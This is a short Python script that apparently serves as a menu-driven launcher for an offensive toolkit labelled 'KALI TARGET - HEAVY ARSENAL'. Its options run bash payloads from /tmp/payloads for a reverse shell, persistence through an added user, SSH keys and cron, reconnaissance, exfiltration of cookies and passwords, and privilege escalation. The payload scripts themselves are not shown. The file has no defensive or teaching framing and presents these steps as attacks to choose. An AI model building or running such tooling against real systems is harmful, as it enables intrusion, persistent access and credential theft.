import os

def menu():
    while True:
        print("\n" + "="*50)
        print(" KALI TARGET - HEAVY ARSENAL ")
        print("="*50)
        print("1. Reverse Shell (Interactive TTY)")
        print("2. Heavy Persistence (User + SSH + Cron)")
        print("3. Heavy Recon (Full Report)")
        print("4. Exfiltrate Data (Cookies, Passwords)")
        print("5. Privilege Escalation Scan")
        print("6. Exit")
        print("="*50)
        
        try:
            choice = input("\n[*] Choose your attack (1-6): ")
        except:
            break
            
        if choice == '1':
            os.system("bash /tmp/payloads/atk_shell.sh")
        elif choice == '2':
            os.system("bash /tmp/payloads/atk_persist_heavy.sh")
        elif choice == '3':
            os.system("bash /tmp/payloads/atk_recon_heavy.sh")
        elif choice == '4':
            os.system("bash /tmp/payloads/atk_exfil_heavy.sh")
        elif choice == '5':
            os.system("bash /tmp/payloads/atk_privesc_heavy.sh")
        elif choice == '6':
            print("[*] Exiting...")
            break
        else:
            print("[!] Invalid option.")

if __name__ == "__main__":
    menu()